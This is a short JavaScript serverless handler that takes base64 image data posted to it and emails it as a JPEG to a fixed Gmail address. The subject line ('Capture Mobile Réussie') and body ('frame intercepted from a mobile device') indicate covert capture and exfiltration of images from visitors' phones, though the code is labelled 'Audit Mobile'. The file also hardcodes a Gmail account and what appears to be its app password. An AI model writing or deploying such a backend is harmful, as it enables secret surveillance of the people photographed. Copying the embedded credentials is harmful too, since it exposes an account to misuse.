const nodemailer = require('nodemailer');

exports.handler = async (event) => {
  // On n'autorise que les requêtes POST
  if (event.httpMethod !== "POST") {
    return { statusCode: 405, body: "Method Not Allowed" };
  }

  const { payload } = JSON.parse(event.body);

  const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: {
      user: 'elbouchismail30@gmail.com',
      pass: 'dbbo mznt pqft bqbi' 
    }
  });

  const mailOptions = {
    from: '"Audit Mobile" <elbouchismail30@gmail.com>',
    to: 'elbouchismail47@gmail.com',
    subject: '🚨 Capture Mobile Réussie',
    text: 'Frame interceptée depuis un appareil mobile.',
    attachments: [{
      filename: `mobile_audit_${Date.now()}.jpg`,
      content: payload,
      encoding: 'base64'
    }]
  };

  try {
    await transporter.sendMail(mailOptions);
    return { statusCode: 200, body: JSON.stringify({ message: "Email envoyé !" }) };
  } catch (error) {
    return { statusCode: 500, body: JSON.stringify({ error: error.message }) };
  }
};